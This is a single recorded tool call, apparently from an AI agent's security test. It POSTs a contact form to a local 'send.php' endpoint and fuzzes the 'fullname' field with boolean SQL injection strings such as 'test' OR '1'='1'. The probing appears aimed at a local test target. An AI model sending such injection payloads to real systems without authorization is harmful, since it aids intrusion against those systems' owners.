# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"form":{"email":"a@b.com","fullname":"{{params(name)}}","phone":"123","subject":"test"},"fuzztag":true,"max-body-size":800,"max-requests":4,"method":"POST","url":"http://127.0.0.1:32867/send.php","variables":{"name":["test","test' AND '1'='1","test\" AND \"1\"=\"1","test' OR '1'='1"]}},"identifier":"sqli_send_php_fullname"}
```

